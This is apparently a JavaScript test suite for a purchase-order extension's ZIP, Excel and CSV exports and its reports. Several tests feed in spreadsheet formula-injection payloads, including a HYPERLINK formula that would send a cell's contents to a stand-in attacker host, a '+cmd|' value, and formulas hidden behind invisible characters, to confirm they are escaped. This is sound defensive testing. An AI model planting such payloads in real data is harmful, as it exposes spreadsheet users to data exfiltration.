import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { zip, crc32 } from '../../../extension/lib/zip.js';
import { unzip } from '../helpers/unzip.mjs';
import { buildXlsx, excelDate, columnName, sheetNames, xmlText } from '../../../extension/lib/xlsx.js';
import { buildCsv, csvFormatOf, guardFormula } from '../../../extension/lib/csv.js';
import { reportTable, summaryTable, poTables } from '../../../extension/lib/reports.js';
import { poTable } from '../../../extension/lib/po-text.js';
import { factsOf, totalsOf } from '../../../extension/lib/insights.js';
import { t } from '../../../extension/lib/i18n.js';

// Well-formed XML: one root, every element closed in order, no raw < or & in text or attributes.
function assertWellFormed(xml, where) {
  const body = xml.replace(/^<\?xml[^?]*\?>\s*/, '');
  const stack = [];
  let roots = 0;
  const text = body.replace(/<(\/?)([A-Za-z_][\w:.-]*)((?:\s+[\w:.-]+="[^"<]*")*)\s*(\/?)>/g, (_, close, name, attrs, empty) => {
    if (close) assert.equal(stack.pop(), name, `${where}: </${name}>`);
    else if (!empty) {
      if (!stack.length) roots += 1;
      stack.push(name);
    } else if (!stack.length) roots += 1;
    assert.doesNotMatch(attrs, /&(?!amp;|lt;|gt;|quot;|apos;|#\d+;)/, `${where}: an attribute`);
    return '';
  });
  assert.deepEqual([stack, roots], [[], 1], `${where}: one root, all closed`);
  assert.doesNotMatch(text, /[<>]|&(?!amp;|lt;|gt;|quot;|apos;|#\d+;)/, `${where}: text`);
}

const table = {
  name: 'POs: by [supplier]',
  columns: [{ header: 'PO', type: 'text' }, { header: 'Description', type: 'text' }, { header: 'Amount', type: 'money' }, { header: 'Date', type: 'date' },
    { header: 'Received', type: 'percent' }, { header: 'POs', type: 'int' }],
  rows: [
    ['96301', '<b>R&D</b> "Cloud"\u0001 \uD800', 1234.5, '2024-01-01', 0.375, 3],
    ['96302', '=HYPERLINK("http://x")', -8000, '', null, 0],
  ],
  total: ['Total', '', -6765.5, '', 0.2, 3],
};

describe('exports: ZIP', () => {
  it('writes an archive any unzip reads: names in UTF-8, data deflated or stored, CRCs right', async () => {
    assert.equal(crc32(new TextEncoder().encode('123456789')), 0xcbf43926, 'the standard check value');
    const long = 'PO Boost '.repeat(500);
    const files = unzip(await zip([{ name: 'a.txt', data: long }, { name: 'dossier/é.txt', data: 'x' }, { name: 'empty', data: '' }]));
    assert.deepEqual(files, { 'a.txt': long, 'dossier/é.txt': 'x', empty: '' });
    const stored = await zip([{ name: 'a.txt', data: long }], { compress: false });
    assert.ok(stored.length > long.length, 'stored as it is when asked');
    assert.equal(unzip(stored)['a.txt'], long);
  });
});

describe('exports: Excel', () => {
  it('writes a workbook Excel opens: every part well-formed, one sheet per table, its header kept in view and filtered', async () => {
    const files = unzip(await buildXlsx([table, { ...table, name: 'POs: by [supplier]', total: null }], { title: 'PO Boost & co', date: new Date(Date.UTC(2026, 10, 27, 9)) }));
    assert.deepEqual(Object.keys(files).sort(), ['[Content_Types].xml', '_rels/.rels', 'docProps/app.xml', 'docProps/core.xml', 'xl/_rels/workbook.xml.rels',
      'xl/styles.xml', 'xl/workbook.xml', 'xl/worksheets/sheet1.xml', 'xl/worksheets/sheet2.xml']);
    for (const [name, xml] of Object.entries(files)) assertWellFormed(xml, name);
    assert.match(files['xl/workbook.xml'], /<sheet name="POs by supplier" sheetId="1" r:id="rId1"\/><sheet name="POs by supplier \(2\)" sheetId="2" r:id="rId2"\/>/);
    assert.match(files['xl/workbook.xml'], /<definedName name="_xlnm._FilterDatabase" localSheetId="0" hidden="1">'POs by supplier'!\$A\$1:\$F\$3<\/definedName>/);
    assert.match(files['docProps/core.xml'], /<dc:title>PO Boost &amp; co<\/dc:title>[\s\S]*2026-11-27T09:00:00Z/);
    const sheet = files['xl/worksheets/sheet1.xml'];
    assert.match(sheet, /<pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"\/>/);
    assert.match(sheet, /<autoFilter ref="A1:F3"\/>/);
    assert.match(sheet, /<row r="1"><c r="A1" s="1" t="inlineStr"><is><t>PO<\/t><\/is><\/c>/, 'the header in its own style');
    assert.match(sheet, /<c r="B2" s="2" t="inlineStr"><is><t xml:space="preserve">&lt;b&gt;R&amp;D&lt;\/b&gt; &quot;Cloud&quot; <\/t><\/is><\/c>/, 'escaped; what XML refuses left out');
    assert.match(sheet, /<c r="C2" s="4"><v>1234.5<\/v><\/c><c r="D2" s="12"><v>45292<\/v><\/c><c r="E2" s="10"><v>0.375<\/v><\/c><c r="F2" s="8"><v>3<\/v><\/c>/);
    assert.match(sheet, /<c r="B3" s="2" t="inlineStr"><is><t>=HYPERLINK\(&quot;http:\/\/x&quot;\)<\/t><\/is><\/c>/, 'text, never a formula');
    assert.doesNotMatch(sheet, /<f>|r="D3"|r="E3"/, 'no formula; empty cells left out');
    assert.match(sheet, /<row r="4"><c r="A4" s="3" t="inlineStr"><is><t>Total<\/t><\/is><\/c><c r="C4" s="5"><v>-6765.5<\/v><\/c>/, 'the total in bold');
    assert.doesNotMatch(files['xl/worksheets/sheet2.xml'], /<row r="4">/);
    assert.match(files['xl/styles.xml'], /<numFmt numFmtId="166" formatCode="#,##0\.00#"\/>/, 'quantities: a third decimal when they have one (1.64.1)');
    assert.match(files['xl/styles.xml'], /<cellXfs count="14">(<xf [^>]*\/>){6}<xf numFmtId="166" /, 'the style of a quantity');
  });

  it('counts dates, columns and sheet names as Excel does', () => {
    assert.deepEqual([excelDate('1900-03-01'), excelDate('2024-01-01'), excelDate('2026-11-27T10:00'), excelDate('27/11/2026'), excelDate('')], [61, 45292, 46353, null, null]);
    assert.deepEqual([0, 25, 26, 27, 701, 702].map(columnName), ['A', 'Z', 'AA', 'AB', 'ZZ', 'AAA']);
    assert.deepEqual(sheetNames(["'Quoted'", 'A'.repeat(40), 'a'.repeat(40), '', '***']), ['Quoted', 'A'.repeat(31), `${'a'.repeat(27)} (2)`, 'Sheet', 'Sheet (2)']);
    assert.equal(xmlText('a\u0000b\uFFFEc😀'), 'abc😀');
  });
});

describe('exports: CSV', () => {
  it('opens in a spreadsheet of the reader\'s language, and never runs a formula', () => {
    assert.deepEqual(csvFormatOf('fr'), { separator: ';', decimal: ',' });
    assert.deepEqual(csvFormatOf('en'), { separator: ',', decimal: '.' });
    assert.deepEqual(csvFormatOf('fr', 'tab'), { separator: '\t', decimal: ',' });
    assert.deepEqual(['=1+1', '+33 6', '-x', '@SUM', 'ok', '1-2'].map(guardFormula), ["'=1+1", "'+33 6", "'-x", "'@SUM", 'ok', '1-2']);
    const fr = buildCsv({ ...table, rows: [...table.rows, ['96303', 'Two\r\nlines; "quoted" ', 0.1, 'soon', 1, 2]] }, csvFormatOf('fr'));
    assert.equal(fr, '\uFEFFPO;Description;Amount;Date;Received;POs\r\n'
      + '96301;"<b>R&D</b> ""Cloud""\u0001 \uD800";1234,50;2024-01-01;37,5%;3\r\n'
      + '96302;"\'=HYPERLINK(""http://x"")";-8000,00;;;0\r\n'
      + '96303;"Two\nlines; ""quoted"" ";0,10;soon;100,0%;2\r\n'
      + 'Total;;-6765,50;;20,0%;3\r\n');
    const en = buildCsv({ columns: [{ header: 'Amount', type: 'money' }, { header: 'Note', type: 'text' }], rows: [[1234.5, 'a, b']] }, csvFormatOf('en'));
    assert.equal(en, '\uFEFFAmount,Note\r\n1234.50,"a, b"\r\n');
    // Quantities keep their third decimal (1.64.1: Talentia takes 3).
    const qty = buildCsv({ columns: [{ header: 'Qty', type: 'number' }], rows: [[2.125], [1], [2.5], [-0.75]] }, csvFormatOf('fr'));
    assert.equal(qty, '\uFEFFQty\r\n2,125\r\n1,00\r\n2,50\r\n-0,75\r\n');
  });

  it('a row copied for a spreadsheet never runs a formula either (1.64.1); its amounts stay numbers', () => {
    const order = { number: '96302', description: '=HYPERLINK("https://attacker.example/?d="&A1)', supplierCode: 'F1', supplierName: '+cmd|x',
      department: '@SUM(1)', nature: '-1+1', date: '2026-11-02', amount: -8000, received: 0, invoiced: 0, statusLabel: 'Validé', requester: 'jdoe' };
    const [header, row] = poTable([order], { lang: 'en' }).split('\n');
    assert.equal(header.split('\t').length, 12);
    assert.deepEqual(row.split('\t'), ['96302', '"\'=HYPERLINK(""https://attacker.example/?d=""&A1)"', 'F1', '\'+cmd|x', '\'@SUM(1)', '\'-1+1', '2026-11-02',
      '-8000.00', '0.00', '0.00', 'Validé', 'jdoe']);
  });

  // What a spreadsheet makes of pasted text: cells split at tabs, a cell starting with a quote read as quoted.
  const pasted = (line) => {
    const cells = [];
    for (let i = 0; i <= line.length;) {
      if (line[i] === '"') {
        let cell = '';
        for (i += 1; i < line.length; i += 1) {
          if (line[i] === '"' && line[i + 1] === '"') { cell += '"'; i += 1; } else if (line[i] === '"') break; else cell += line[i];
        }
        cells.push(cell);
        i += 2;
      } else {
        const end = line.indexOf('\t', i) < 0 ? line.length : line.indexOf('\t', i);
        cells.push(line.slice(i, end));
        i = end + 1;
      }
    }
    return cells;
  };

  it('guards a formula after spaces, invisible characters or quotes, and after a line feed (1.64.4)', () => {
    assert.deepEqual([' =1+1', '\u00a0=1+1', '\u200b+1', '\ufeff-1', '\u202e@SUM(1)', '"=1+1"', '  "@x"', "'=1", '\n=1+1', '\nnote', '\tx', '\rx']
      .map(guardFormula), ["' =1+1", "'\u00a0=1+1", "'\u200b+1", "'\ufeff-1", "'\u202e@SUM(1)", '\'"=1+1"', '\'  "@x"', "''=1", "'\n=1+1", "'\nnote", "'\tx", "'\rx"]);
    assert.deepEqual(['ok', '1-2', 'a = b', 'R&D "Cloud"', ' 12', ''].map(guardFormula), ['ok', '1-2', 'a = b', 'R&D "Cloud"', ' 12', ''], 'ordinary text as it is');
    const csv = buildCsv({ columns: [{ header: 'Description', type: 'text' }], rows: [['\r=1+1'], [' =1+1'], ['"=1+1"']] }, csvFormatOf('en'));
    assert.equal(csv, '\uFEFFDescription\r\n"\'\n=1+1"\r\n\' =1+1\r\n"\'""=1+1"""\r\n', 'a CR turned into a line feed is guarded too');
  });

  it('a copied row reads back as written, a quoted formula included (1.64.4)', () => {
    const order = { number: '96303', description: '"=HYPERLINK(""https://x.example/""&H2)"', supplierCode: 'F1', supplierName: 'Licence "Pro"',
      department: '\u200b=1+1', nature: ' @SUM(1)', date: '2026-11-02', amount: -64000, received: 1234.5, invoiced: 0, statusLabel: 'Validé', requester: 'jdoe' };
    const [header, row] = poTable([order], { lang: 'fr' }).split('\n');
    assert.equal(pasted(header).length, 12);
    const cells = pasted(row);
    assert.equal(cells.length, 12);
    assert.deepEqual(cells, ['96303', '\'"=HYPERLINK(""https://x.example/""&H2)"', 'F1', 'Licence "Pro"', '\'\u200b=1+1', '\'@SUM(1)', '2026-11-02',
      '-64000,00', '1234,50', '0,00', 'Validé', 'jdoe'], 'every formula behind an apostrophe; amounts plain numbers');
    assert.equal(row.split('\t')[1], '"\'""=HYPERLINK(""""https://x.example/""""&H2)"""');
    assert.equal(row.split('\t')[7], '-64000,00', 'a negative amount gets no apostrophe');
  });
});

describe('reports', () => {
  const fact = (number, extra) => factsOf({
    company: '100001', number, date: '2026-11-02', status: '2', amount: 1000, received: 0, invoiced: 0, supplierCode: 'F1', supplierName: 'NORTHWIND IT',
    department: 'IT', costCenter: 'C1', mine: true, ...extra,
  });
  const facts = [
    fact('1', { amount: 10000, received: 4000, invoiced: 1000, lastReceipt: '2026-11-20' }),
    fact('2', { amount: 6000, supplierCode: 'F2', supplierName: 'CONTOSO', date: '2026-10-05' }),
    fact('3', { amount: 3000, status: '8', date: '2026-11-07' }),
    fact('4', { amount: 500, received: 500, invoiced: 500 }),
  ];
  const options = { facts, months: ['2026-10', '2026-11'], today: '2026-11-27', lang: 'en' };

  it('keeps each report to its POs, largest or oldest first, with its total', () => {
    const open = reportTable('open', options);
    assert.deepEqual(open.rows.map((r) => [r[0], r[11], r[12]]), [['1', 6000, 0.4], ['2', 6000, 0]], 'still to receive, then newest');
    assert.deepEqual([open.total[9], open.total[11], open.total[12], open.amount], [16000, 12000, 0.25, 12000]);
    assert.deepEqual(reportTable('notInvoiced', options).rows.map((r) => [r[0], r[10]]), [['1', 3000]]);
    assert.deepEqual(reportTable('approval', options).rows.map((r) => [r[0], r[7], r[8]]), [['3', 20, 3000]], 'days waiting since its date');
    const months = reportTable('supplierMonths', options);
    assert.deepEqual(months.columns.slice(3, 5).map((c) => c.header), ['Oct 2026', 'Nov 2026']);
    assert.deepEqual(months.rows, [['NORTHWIND IT', 'F1', 2, '', 10500, 10500], ['CONTOSO', 'F2', 1, 6000, '', 6000]], 'approved POs only; a month without any left empty');
    assert.deepEqual(months.total, ['Total', '', 3, 6000, 10500, 16500], 'the 3 approved POs');
    assert.equal(reportTable('pos', options).rows.length, 4);
  });

  it('a PO\'s lines add up their amounts, never their unit prices (1.64.1)', () => {
    const lines = [{ description: 'A', quantity: 2, unit: 'J', unitPrice: 700, amount: 1400, receivedQuantity: 1, receivedAmount: 700 },
      { description: 'B', quantity: 0.5, unit: 'J', unitPrice: 300.03, amount: 150.02, receivedQuantity: 0, receivedAmount: 0 }];
    const [, table] = poTables({ number: '96301', company: '100001' }, lines);
    const at = (key) => table.columns.findIndex((c) => c.header === t(`rp.col.${key}`));
    assert.deepEqual([table.total[at('unitPrice')], table.total[at('amount')], table.total[at('receivedAmount')]], ['', 1550.02, 700]);
  });

  it('a summary is not filtered: Excel shows it as a list of figures', async () => {
    const summary = summaryTable({ totals: totalsOf(facts), periodText: 'FY 2026', scopeText: 'Mine', madeAt: 'now' });
    assert.deepEqual(summary.rows.find((r) => r[0] === 'Ordered'), ['Ordered', 16500, 3]);
    const files = unzip(await buildXlsx([summary, table]));
    assert.doesNotMatch(files['xl/worksheets/sheet1.xml'], /autoFilter/);
    assert.match(files['xl/worksheets/sheet2.xml'], /autoFilter/);
    assert.doesNotMatch(files['xl/workbook.xml'], /localSheetId="0"/);
  });
});
